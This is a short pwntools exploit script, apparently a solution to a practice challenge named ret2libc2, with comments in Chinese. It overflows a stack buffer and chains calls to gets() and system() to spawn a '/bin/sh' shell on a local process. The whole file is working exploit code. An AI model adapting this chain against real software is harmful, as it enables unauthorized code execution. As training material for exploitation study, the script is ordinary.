from pwn import *

context.log_level = 'info'

gets_plt   = 0x8049050
system_plt = 0x8049070
buf2       = 0x804c060
main       = 0x80491b6

p = process('./ret2libc2')

# ---- 第一轮：gets(buf2) 写入 "/bin/sh"，然后回到 main ----
p.recvline()                                  # 吃掉 banner
p.sendline(b'A' * 104 + p32(gets_plt) + p32(main) + p32(buf2))
p.sendline(b'/bin/sh')                        # 这就是 gets(buf2) 的输入

# ---- 第二轮：system(buf2) ----
p.recvline()                                  # 第二轮 banner
p.sendline(b'A' * 104 + p32(system_plt) + p32(0xdeadbeef) + p32(buf2))

p.interactive()